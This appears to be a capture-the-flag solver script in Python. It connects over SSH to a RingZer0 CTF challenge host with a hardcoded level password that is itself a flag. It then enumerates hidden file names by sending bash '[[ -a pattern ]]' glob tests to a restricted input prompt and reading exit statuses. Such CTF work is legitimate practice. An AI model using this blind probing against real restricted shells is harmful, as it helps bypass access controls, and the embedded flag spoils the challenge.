#!/usr/bin/env python3
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_until_prompt(chan, seconds=8.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            text = "".join(chunks)
            if "Your input:" in text:
                return text
        time.sleep(0.05)
    return "".join(chunks)


def ok(chan, line):
    chan.sendall(line + "\n")
    out = read_until_prompt(chan)
    return "Exit status: 0" in out, out.replace("\r", "").replace("\n", "|")


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    read_until_prompt(chan)
    patterns = [".", "..", "A"]
    for n in range(1, 17):
        patterns.append("[a-z]" * n)
        patterns.append("[A-Z]" * n)
    for n1 in range(1, 10):
        for n2 in range(1, 6):
            patterns.append("[a-z]" * n1 + "." + "[a-z]" * n2)
    for pat in patterns:
        line = f"[[ -a {pat} ]]"
        success, out = ok(chan, line)
        if success:
            print(f"EXISTS {pat}")
        print(f"TEST {pat} success={success} out={out[:160]}", flush=True)
    chan.close()
    client.close()


if __name__ == "__main__":
    main()
